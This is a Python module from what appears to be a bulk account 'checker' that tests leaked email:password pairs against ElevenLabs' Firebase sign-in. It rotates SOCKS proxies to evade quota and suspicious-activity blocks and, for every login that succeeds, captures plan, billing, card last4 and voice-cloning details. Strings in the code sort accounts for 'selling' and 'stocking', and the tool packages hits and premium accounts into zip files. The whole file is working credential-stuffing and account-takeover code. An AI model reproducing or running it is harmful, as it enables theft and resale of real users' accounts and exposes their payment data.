"""ElevenLabs checker (requests-only, no browser).

Firebase Auth underneath (project xi-labs, public web apiKey
from elevenlabs.io bundle) proven dummy 2026-12-16:
  POST identitytoolkit.googleapis.com/v1/accounts:signInWithPassword
  dummy -> 400 INVALID_LOGIN_CREDENTIALS (real verdict, no
  captcha) direct + owned Render egress 18081-18085 (curl_cffi;
  plain requests SOCKS to googleapis times out).
Live sample (Mohamad file): password-correct but unverified
accounts -> BLOCKING_FUNCTION_ERROR_RESPONSE "email has not
been verified" (password proven, account unusable -> Problem);
MFA accounts -> mfaPendingCredential (password proven, 2FA,
no token); fast same-IP attempts -> QUOTA_EXCEEDED, so checks
rotate direct + 18081-18085 and a quota/network verdict retries
the next route instead of surfacing. Never free proxies.
Capture with the Firebase ID token (Bearer) on
api.elevenlabs.io: GET /v1/user/subscription (Extended schema:
tier/status/character_count/limit/reset, voice slots, currency,
billing_period, next_invoice/open_invoices, pending_change),
GET /v1/user (name/created_at/seat_type/workspace; xi_api_key
is NEVER captured), Firebase accounts:lookup (emailVerified,
createdAt, mfaInfo, disabled). Premium = explicit paid tier
(Starter/Go/Creator/Pro/Business/Scale/Enterprise) with status
active only; trialing/grant/free never premium, past_due/
incomplete = On-Hold, login alone = plan unknown (never Free,
never stocked), 2FA/problem excluded. Missing hidden.
Credentials direct/owned egress only. Tokens never printed.
"""
from __future__ import annotations

import os
import re
import threading
import time

import streamcheck as sc

SERVICE = "ElevenLabs"
EMOJI = "🎙️"
CMD = "elevenlabs"
TV_CMD = "elevenlabs"
BULK_CAP = 500
BULK_CONCURRENCY = 5  # 5 owned egress routes 18081-18085
GATE_START = 2
BULK_DELAY_S = 0.5
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
FIREBASE_KEY = "AIzaSyBSsRE_1Os04-bxpd5JTLIniy3UK4OqKys"
API = "https://api.elevenlabs.io"
API_US = "https://api.us.elevenlabs.io"
SESSION_COOKIE_NAMES = ()

parse_elevenlabs_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_elevenlabs_cookies(data, filename=""):
    return []


def extract_elevenlabs_code(text):
    return None


def _proxies():
    """Direct + owned Render egress 18081-18085 round-robin.
    ELEVENLABS_PROXIES overrides. Never a free pool."""
    env = os.environ.get("ELEVENLABS_PROXIES", "").strip()
    if env:
        return [x.strip() for x in env.split(",") if x.strip()]
    # Owned egress only: sandbox direct route flaps/tarpits
    # googleapis (2026-12-16), egress routes answer in ~1-4s.
    pool = ["socks5h://127.0.0.1:%d" % port
            for port in (18081, 18082, 18083, 18084, 18085)]
    return pool


_ROT = {"idx": 0, "bad_until": {}}
_ROT_LOCK = threading.Lock()
ROTATE_VERDICTS = ("network_timeout", "network",
                   "rate_limited", "bot_blocked")


def _next_proxy():
    pool = _proxies()
    now = time.time()
    with _ROT_LOCK:
        for _ in range(len(pool)):
            cand = pool[_ROT["idx"] % len(pool)]
            _ROT["idx"] += 1
            if _ROT["bad_until"].get(cand, 0) <= now:
                return cand
        return min(pool,
                   key=lambda x: _ROT["bad_until"].get(x, 0))


def _mark_bad(proxy, seconds=120):
    with _ROT_LOCK:
        _ROT["bad_until"][proxy] = time.time() + seconds


def _session(proxy=None):
    return sc.make_session(
        "https://identitytoolkit.googleapis.com",
        "https://elevenlabs.io/app/sign-in", proxy=proxy)


def _fail(verdict, detail, email=None, alive=False, cap=None):
    capture = {"email_masked": sc.mask_email(email),
               "checked_at": sc.checked_at()}
    if cap:
        capture.update(cap)
    return {"alive": alive, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": capture, "token": None}


_SENSITIVE = {"token", "accesstoken", "refreshtoken",
              "password", "idtoken", "email", "secret",
              "apikey", "api_key", "xi_api_key",
              "xi_api_key_preview", "referral_link_code",
              "partnerstack_partner_default_link", "picture",
              "photo_url", "photourl"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 5:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE or \
                    "api_key" in str(k).lower():
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:2]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                out[path] = v if isinstance(
                    v, (bool, int, float)) else str(v)[:80]
    elif isinstance(obj, list):
        for x in obj[:2]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(*bodies):
    extra = {}
    for body in bodies:
        if isinstance(body, dict):
            for path, value in _flatten(body).items():
                if isinstance(value, str) and "@" in value:
                    value = re.sub(
                        r"[\w.+-]+@[\w.-]+",
                        lambda m: sc.mask_email(m.group(0))
                        or "***", value)
                extra.setdefault(path, value)
    return dict(list(extra.items())[:60]) or None


_PAID_TIERS = {"starter": "Starter", "go": "Go",
               "creator": "Creator", "pro": "Pro",
               "growing_business": "Business",
               "business": "Business", "scale": "Scale",
               "enterprise": "Enterprise"}


def _tier_label(tier_raw):
    """(label, paid) from raw tier; dated scale_2024_08_10 and
    grant_tier_1_2025_07_23 normalise to Scale / Grant."""
    tier = str(tier_raw or "").strip().lower()
    if not tier:
        return None, False
    base = re.sub(r"(_\d{4}_\d{2}_\d{2}|_tier_\d+.*)$", "",
                  tier)
    if base in _PAID_TIERS:
        return _PAID_TIERS[base], True
    if tier.startswith("scale"):
        return "Scale", True
    if tier.startswith("grant"):
        return "Grant", False
    if tier == "free":
        return "Free", False
    if tier == "trial":
        return "Trial", False
    return tier.replace("_", " ").title(), False


def _money(cents, currency):
    if cents is None:
        return None
    try:
        amount = float(cents) / 100.0
    except (TypeError, ValueError):
        return None
    text = "%.2f" % amount
    return ("%s %s" % (text, str(currency).upper())
            if currency else text)


def build_capture(email, login_data, user, sub, lookup=None,
                  live_check=""):
    login_data = login_data or {}
    user = user or {}
    sub = sub or {}
    if not sub and isinstance(user.get("subscription"), dict):
        sub = user["subscription"]
    lookup = lookup or {}
    tier_raw = sub.get("tier")
    tier_label, paid_tier = _tier_label(tier_raw)
    status_raw = str(sub.get("status") or "").strip().lower()
    pending = sub.get("pending_change") \
        if isinstance(sub.get("pending_change"), dict) else {}
    next_invoice = sub.get("next_invoice") \
        if isinstance(sub.get("next_invoice"), dict) else {}
    open_invoices = sub.get("open_invoices") \
        if isinstance(sub.get("open_invoices"), list) else []
    currency = sub.get("currency")
    alive = bool(login_data)
    have_sub = bool(sub)
    on_hold = bool(paid_tier and status_raw in
                   ("past_due", "incomplete")) or None
    problem = bool(status_raw == "free_disabled"
                   or lookup.get("disabled") is True) or None
    trialing = bool(status_raw == "trialing"
                    or tier_label == "Trial") or None
    premium = bool(paid_tier and status_raw == "active"
                   and not problem)
    # Expiry: pending cancellation date wins; else the next
    # invoice payment attempt is the renewal/expiry evidence.
    expiry = None
    auto_renew = None
    if pending.get("kind") == "cancellation":
        expiry = sc.fmt_date(pending.get("timestamp_seconds"))
        auto_renew = "OFF"
    elif pending.get("kind") == "change":
        expiry = sc.fmt_date(pending.get("timestamp_seconds"))
        auto_renew = "OFF (pending change)"
    next_payment = None
    attempt = next_invoice.get("next_payment_attempt_unix")
    if isinstance(attempt, (int, float)) and attempt > 0:
        next_payment = sc.fmt_date(attempt)
    if not expiry and paid_tier:
        expiry = next_payment
    if auto_renew is None and premium:
        auto_renew = "ON"
    days = sc.days_left(expiry) if paid_tier else None
    if premium and days is not None and days < 0:
        # Active tier but next attempt date already past
        # (renewal processing): keep next_payment_date, do
        # not let a stale date read as expired.
        expiry = None
        days = None
    expired = bool(paid_tier and days is not None and days < 0
                   and not on_hold
                   and status_raw != "active")
    if premium:
        membership = "Premium"
        plan = "ElevenLabs " + tier_label
    elif on_hold:
        membership = "On-Hold"
        plan = "ElevenLabs " + tier_label
    elif expired:
        membership = "Expired"
        plan = "ElevenLabs %s (expired)" % tier_label
    elif problem:
        membership = "Problem"
        plan = ("ElevenLabs " + tier_label
                if tier_label else None)
    elif trialing:
        membership = "Trial"
        plan = "ElevenLabs " + (tier_label or "Trial")
    elif have_sub and tier_label == "Free":
        membership = "Free"
        plan = "Free / no subscription"
    elif have_sub and tier_label:
        membership = tier_label
        plan = "ElevenLabs " + tier_label
    else:
        membership = None
        plan = None
    plan_unknown = bool(alive and not have_sub) or None
    used = sub.get("character_count")
    limit = sub.get("character_limit")
    remaining = None
    if isinstance(used, (int, float)) and \
            isinstance(limit, (int, float)):
        remaining = max(int(limit) - int(used), 0)
    overage = sub.get("current_overage") \
        if isinstance(sub.get("current_overage"), dict) else {}
    merged = {"sub": sub, "user": user, "lookup": lookup}
    cap = {
        "membership": membership,
        "plan": plan,
        "tier": tier_label,
        "subscription_status": (
            "On Hold (%s)" % status_raw if on_hold else
            "Expired" if expired else
            status_raw.replace("_", " ").title()
            if status_raw else
            "Plan unknown" if plan_unknown else None),
        "is_premium": (premium if have_sub else None)
                      if alive else None,
        "plan_active": bool(premium) if have_sub else None,
        "plan_unknown": plan_unknown,
        "expiry": expiry,
        "next_payment_date": next_payment,
        "days_left": days,
        "auto_renew": auto_renew,
        "on_hold": on_hold,
        "trial": trialing,
        "problem": problem,
        "billing_period": (
            str(sub["billing_period"]).replace(
                "_period", "").replace("_", " ")
            if sub.get("billing_period") else None),
        "price": _money(next_invoice.get("amount_due_cents"),
                        currency),
        "currency": (str(currency).upper()
                     if currency else None),
        "next_invoice_amount": _money(
            next_invoice.get("amount_due_cents"), currency),
        "invoice_subtotal": _money(
            next_invoice.get("subtotal_cents"), currency),
        "invoice_tax": _money(next_invoice.get("tax_cents"),
                              currency),
        "payment_intent_status": sc.scalar(
            next_invoice.get("payment_intent_status")),
        "open_invoices_count": (len(open_invoices)
                                if open_invoices else None),
        "has_open_invoices": sub.get("has_open_invoices")
                             or None,
        "current_overage": (
            "%s %s" % (overage.get("amount"),
                       str(overage.get("currency")
                           or "").upper())
            if overage.get("amount") not in (None, "", "0",
                                             "0.0", 0)
            else None),
        "pending_change": (
            "%s%s" % (pending.get("kind"),
                      " to " + str(pending["next_tier"])
                      if pending.get("next_tier") else "")
            if pending.get("kind") else None),
        "payment_method": sc.scalar(sc.deep(merged, (
            "payment_method", "card_brand", "brand"))),
        "payment_last4": sc.scalar(sc.deep(merged, (
            "last4", "card_last4", "last_four"))),
        "character_count": used if have_sub else None,
        "character_limit": limit if have_sub else None,
        "characters_remaining": remaining,
        "credits_reset": sc.fmt_date(
            sub.get("next_character_count_reset_unix")),
        "character_refresh_period": (
            str(sub["character_refresh_period"]).replace(
                "_period", "").replace("_", " ")
            if sub.get("character_refresh_period") else None),
        "voice_slots_used": sub.get("voice_slots_used")
                            if have_sub else None,
        "voice_limit": sub.get("voice_limit")
                       if have_sub else None,
        "professional_voice_slots_used": sub.get(
            "professional_voice_slots_used") if have_sub
            else None,
        "professional_voice_limit": sub.get(
            "professional_voice_limit") if have_sub else None,
        "instant_voice_cloning": sub.get(
            "can_use_instant_voice_cloning") if have_sub
            else None,
        "professional_voice_cloning": sub.get(
            "can_use_professional_voice_cloning") if have_sub
            else None,
        "can_extend_character_limit": sub.get(
            "can_extend_character_limit") if have_sub else None,
        "username": sc.scalar(
            user.get("name") or user.get("first_name")
            or login_data.get("displayName")
            or lookup.get("displayName")),
        "seat_type": sc.scalar(user.get("seat_type")),
        "workspace_id": sc.scalar(user.get("workspace_id")),
        "email_masked": sc.mask_email(email),
        "email_verified": lookup.get("emailVerified"),
        "country": sc.scalar(sc.deep(merged, (
            "country", "country_code"))),
        "member_since": sc.fmt_date(
            user.get("created_at")
            or (int(lookup["createdAt"]) / 1000
                if str(lookup.get("createdAt") or "").isdigit()
                else lookup.get("createdAt"))),
        "last_login": sc.fmt_date(
            int(lookup["lastLoginAt"]) / 1000
            if str(lookup.get("lastLoginAt") or "").isdigit()
            else lookup.get("lastLoginAt")),
        "twofa": True if lookup.get("mfaInfo") else None,
        "extra_fields": _extra_fields(
            {"subscription": sub, "user": user}),
        "account_id": sc.scalar(
            user.get("user_id") or login_data.get("localId")),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap


def _api_get(s, token, base, path):
    resp = s.get(base + path, timeout=20,
        headers={"Authorization": "Bearer " + token,
                 "Origin": "https://elevenlabs.io",
                 "Referer": "https://elevenlabs.io/app/"})
    if resp.status_code == 200:
        return sc.resp_json(resp)
    return None


def _check_once(email, password, s):
    try:
        resp = s.post(
            "https://identitytoolkit.googleapis.com/v1/"
            "accounts:signInWithPassword?key=" + FIREBASE_KEY,
            timeout=25,
            headers={"Origin": "https://elevenlabs.io",
                     "Referer":
                         "https://elevenlabs.io/app/sign-in",
                     "X-Client-Version":
                         "Chrome/JsCore/11.0.0/FirebaseCore-web"},
            json={"email": email, "password": password,
                  "returnSecureToken": True})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "ElevenLabs login %s — password NOT "
                     "proven wrong." % type(exc).__name__, email)
    body = sc.resp_json(resp)
    if resp.status_code != 200:
        msg = str((body.get("error") or {}).get("message")
                  or "")
        if msg in ("INVALID_LOGIN_CREDENTIALS",
                   "EMAIL_NOT_FOUND", "INVALID_PASSWORD",
                   "INVALID_EMAIL"):
            return _fail("wrong_password",
                         "ElevenLabs email/password doesn't "
                         "match.", email)
        if "not been verified" in msg:
            cap = build_capture(
                email, {"localId": None}, {}, {},
                {"emailVerified": False},
                live_check="password ok; email not verified, "
                           "sign-in blocked")
            cap["login_route"] = "Firebase mail:pass"
            cap["membership"] = "Email unverified"
            cap["subscription_status"] = "Email unverified"
            cap["problem"] = True
            cap["is_premium"] = None
            cap["plan_unknown"] = True
            return {"alive": True,
                    "verdict": "email_unverified",
                    "detail": "ElevenLabs password ok — "
                              "email not verified, sign-in "
                              "blocked, plan unknown.",
                    "email": email, "capture": cap,
                    "token": None}
        if "BLOCKING_FUNCTION" in msg or \
                "suspicious activity" in msg.lower():
            return _fail("bot_blocked",
                         "ElevenLabs denied login due to "
                         "suspicious activity — password NOT "
                         "proven wrong, plan unknown. "
                         "Cooldown / rotate egress.", email)
        if "QUOTA_EXCEEDED" in msg or \
                "TOO_MANY_ATTEMPTS" in msg:
            return _fail("rate_limited",
                         "ElevenLabs sign-in quota on this "
                         "egress — password NOT proven wrong.",
                         email)
        if "USER_DISABLED" in msg:
            cap = build_capture(email, {}, {}, {}, {},
                                live_check="account disabled")
            cap["problem"] = True
            cap["membership"] = "Problem"
            cap["subscription_status"] = "Disabled"
            return {"alive": True,
                    "verdict": "account_disabled",
                    "detail": "ElevenLabs account disabled.",
                    "email": email, "capture": cap,
                    "token": None}
        classified = sc.classify_error(
            SERVICE, resp.status_code, resp.text or "")
        if classified:
            return _fail(classified[0], classified[1], email)
        return _fail("login_rejected",
                     "ElevenLabs login HTTP %s %s — not "
                     "proven wrong password."
                     % (resp.status_code,
                        re.sub(r"[\w.+-]+@[\w.-]+", "<mail>",
                               msg)[:120]), email)
    if body.get("mfaPendingCredential"):
        cap = build_capture(
            email, body, {}, {},
            live_check="password ok; MFA required, no token")
        cap["login_route"] = "Firebase mail:pass (MFA)"
        cap["twofa"] = True
        cap["is_premium"] = None
        cap["plan"] = None
        cap["membership"] = None
        cap["plan_unknown"] = True
        cap["subscription_status"] = "Plan unknown"
        return {"alive": True, "verdict": "twofa",
                "detail": "ElevenLabs password ok — 2FA/MFA "
                          "required, plan unknown, not for "
                          "selling.",
                "email": email, "capture": cap, "token": None}
    token = body.get("idToken") or ""
    if not token:
        return _fail("login_rejected",
                     "ElevenLabs login returned no token — "
                     "plan unknown.", email, alive=True)
    notes = "login ok"
    sub = {}
    user = {}
    lookup = {}
    try:
        got = _api_get(s, token, API, "/v1/user/subscription")
        if not got:
            got = _api_get(s, token, API_US,
                           "/v1/user/subscription")
        if isinstance(got, dict) and got:
            sub = got
            notes += "; subscription ok"
        got = _api_get(s, token, API, "/v1/user")
        if isinstance(got, dict) and got:
            user = got
            notes += "; user ok"
        resp = s.post(
            "https://identitytoolkit.googleapis.com/v1/"
            "accounts:lookup?key=" + FIREBASE_KEY,
            timeout=20,
            headers={"Origin": "https://elevenlabs.io",
                     "Referer": "https://elevenlabs.io/app/"},
            json={"idToken": token})
        if resp.status_code == 200:
            users = sc.resp_json(resp).get("users") or []
            if users and isinstance(users[0], dict):
                lookup = users[0]
                notes += "; lookup ok"
    except Exception as exc:
        notes += "; capture %s" % type(exc).__name__
    if not sub and not user:
        notes += "; capture failed, plan unknown"
    cap = build_capture(email, body, user, sub, lookup,
                        live_check=notes)
    cap["login_route"] = "Firebase mail:pass"
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "ElevenLabs 2FA enabled — not for "
                          "selling.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "ElevenLabs account problem "
                          "(disabled) — never stocked.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "ElevenLabs login ok.", "email": email,
            "capture": cap, "token": None}


def check_elevenlabs_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session)
    result = None
    for attempt in range(3):
        proxy = _next_proxy()
        result = _check_once(email, password, _session(proxy))
        if result["verdict"] not in ROTATE_VERDICTS:
            return result
        _mark_bad(proxy)
        if attempt < 2:
            time.sleep(1.0 + attempt)
    return result


def check_elevenlabs_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "ElevenLabs cookie files not supported — "
                 "send mail:pass.")


def try_elevenlabs_tv_login(code, accounts,
                            session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "ElevenLabs has no TV login.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Tier", "tier"), ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Trial", "trial"),
    ("Billing period", "billing_period"),
    ("Price", "price"), ("Currency", "currency"),
    ("Next invoice", "next_invoice_amount"),
    ("Invoice subtotal", "invoice_subtotal"),
    ("Invoice tax", "invoice_tax"),
    ("Payment intent", "payment_intent_status"),
    ("Open invoices", "open_invoices_count"),
    ("Has open invoices", "has_open_invoices"),
    ("Current overage", "current_overage"),
    ("Pending change", "pending_change"),
    ("Payment", "payment_method"),
    ("Card last4", "payment_last4"),
    ("Characters used", "character_count"),
    ("Character limit", "character_limit"),
    ("Characters remaining", "characters_remaining"),
    ("Credits reset", "credits_reset"),
    ("Refresh period", "character_refresh_period"),
    ("Voice slots used", "voice_slots_used"),
    ("Voice limit", "voice_limit"),
    ("Professional voices used",
     "professional_voice_slots_used"),
    ("Professional voice limit", "professional_voice_limit"),
    ("Instant voice cloning", "instant_voice_cloning"),
    ("Professional voice cloning",
     "professional_voice_cloning"),
    ("Can extend limit", "can_extend_character_limit"),
    ("Username", "username"), ("Seat type", "seat_type"),
    ("Workspace ID", "workspace_id"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Member since", "member_since"),
    ("Last login", "last_login"), ("2FA", "twofa"),
    ("Problem", "problem"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "price",
            "next_invoice_amount", "payment_method",
            "payment_last4"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "tier", "subscription_status",
      "is_premium", "plan_active", "expiry",
      "next_payment_date", "days_left", "auto_renew",
      "on_hold", "trial", "billing_period", "price",
      "currency", "pending_change")),
    ("Credits & voices", "sparkles", "✨",
     ("character_count", "character_limit",
      "characters_remaining", "credits_reset",
      "character_refresh_period", "voice_slots_used",
      "voice_limit", "professional_voice_slots_used",
      "professional_voice_limit", "instant_voice_cloning",
      "professional_voice_cloning",
      "can_extend_character_limit", "current_overage")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_last4",
      "next_invoice_amount", "invoice_subtotal",
      "invoice_tax", "payment_intent_status",
      "open_invoices_count", "has_open_invoices")),
    ("Account", "user", "👤",
     ("username", "seat_type", "workspace_id",
      "email_masked", "email_verified", "country",
      "member_since", "last_login", "twofa", "problem",
      "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA,
                            mailpass)


def format_elevenlabs_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_elevenlabs_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail,
                             CMD)


def format_elevenlabs_progress(done, total, hits=0, premium=0,
                               free=0, failed=0,
                               stage="checking", skipped=0,
                               elapsed_s=None, last_hits=None,
                               bad=None, errors=None,
                               on_hold=0, expired=0):
    return sc.format_progress(
        SERVICE, EMOJI, done, total, hits, premium, free,
        failed, stage, skipped, elapsed_s=elapsed_s,
        last_hits=last_hits, bad=bad, errors=errors,
        on_hold=on_hold, expired=expired)


def format_elevenlabs_summary(results, total, meta=None,
                              stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results,
                                source_name)
